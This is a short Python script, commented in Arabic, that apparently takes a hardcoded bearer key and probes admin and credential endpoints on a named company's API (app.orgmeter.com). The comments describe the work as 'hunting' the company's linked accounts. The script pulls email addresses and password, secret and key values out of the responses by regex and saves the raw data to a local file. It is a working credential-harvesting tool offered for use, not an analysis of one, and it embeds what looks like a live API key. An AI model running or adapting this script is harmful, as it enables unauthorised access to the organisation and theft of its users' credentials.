#!/usr/bin/env python3
import requests
import json
import re

# المفتاح الذي تملكه
KEY = "9288547C877DBDAA2E228917A0B9F47A0DC0C6E577275CB670C75E7F"
BASE_URL = "https://app.orgmeter.com"

HEADERS = {
    "Authorization": f"Bearer {KEY}",
    "Accept": "application/json"
}

# المسارات التي من المحتمل جداً أن تخزن "الحسابات المربوطة"
CREDENTIAL_PATHS = [
    "/api/v1/admin/users/list",
    "/api/v1/company/settings/integrations",
    "/api/v1/auth/internal/accounts",
    "/api/v1/system/users/credentials"
]

def hunt_credentials():
    print("[*] بدء عملية صيد الحسابات المربوطة بالشركة...")
    
    for path in CREDENTIAL_PATHS:
        url = BASE_URL + path
        try:
            response = requests.get(url, headers=HEADERS, timeout=10)
            if response.status_code == 200:
                data = response.text
                
                # البحث عن أنماط الإيميلات
                emails = re.findall(r'[a-zA-Z0-9._%+-]+@[a-zA-Z0-9.-]+\.[a-zA-Z]{2,}', data)
                # البحث عن كلمات السر أو التوكنات (نبحث عن قيم بجانب كلمة password)
                passwords = re.findall(r'"(?:password|pwd|secret|key)":"([^"]+)"', data)
                
                if emails:
                    print(f"[V] نجاح! تم العثور على بيانات في المسار: {path}")
                    with open("extracted_accounts.txt", "a") as f:
                        f.write(f"\n--- Accounts from {path} ---\n")
                        f.write(f"Data found: {data}\n")
                    print(f"[!] تم استخراج {len(emails)} بريد إلكتروني.")
            else:
                print(f"[-] المسار {path} مغلق أو غير موجود.")
        except:
            print(f"[!] خطأ في الاتصال بالمسار {path}")

if __name__ == "__main__":
    hunt_credentials()
    print("\n[V] العملية انتهت. تحقق من ملف extracted_accounts.txt لرؤية الحسابات.")
